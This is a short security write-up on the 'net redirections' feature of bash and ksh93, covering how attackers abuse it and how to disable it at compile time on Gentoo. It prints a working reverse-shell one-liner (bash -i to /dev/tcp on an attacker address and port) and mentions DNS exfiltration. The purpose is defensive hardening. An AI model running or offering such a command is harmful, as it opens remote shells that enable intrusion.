# Summary
Several Unix shells such as [bash](https://en.wikipedia.org/wiki/Bash_(Unix_shell)) or [ksh93](https://github.com/att/ast) implement `net redirections`. This feature allow you (or an attacker with the ability to execute shell commands) to [redirect](https://www.gnu.org/software/bash/manual/html_node/Redirections.html) the input and output to a stateless UDP or an established TCP socket. This features is frequently used by attackers to establish non-interactive shells by injecting commands such as:
```
$ bash -i >& /dev/tcp/10.10.1.2/31337 0>&1
```

This feature can also be abused to craft valid DNS queries in such a way that a victim's DNS forwarder will trustfully forward these queries to the world-wide internet, and in particular to the attacker's authoritative DNS server(s). This feature open up innovative exploitation and exfiltration opportunities, such as client-less data ex-filtration over the DNS channel (see the [cldexfil](https://github.com/e3prom/miscsec/tree/master/cldexfil) project page for more information).

# Feature support
The table below includes a non-exhaustive list of shells that implement and support the `net redirections` feature:

| Shell       | Version         |
| ----------- | --------------- |
| ATT ksh     | ksh93           |
| GNU Bash    | 2.04 and higher |

# Disabling net redirections
The `net redirections` feature is enabled by default on all major Linux and Unix distributions such as Ubuntu, Arch Linux, Gentoo and CentOS, with a few notable exceptions like Debian and OpenBSD.

For security reasons you may want to disable the `net redirections` feature entirely at compile time.

## Disabling bash's `net-redirections` at compile-time
### Gentoo Linux
#### one-time change and re-compilation
```
# EXTRA_ECONF="--disable-net-redirections" emerge --ask --verbose bash
```
#### persistent configuration options
```
# echo 'EXTRA_ECONF="--disable-net-redirections"' > /etc/portage/env/bash.conf
# echo 'app-shells/bash bash.conf' >> /etc/portage/package.env
# emerge app-shells/bash
```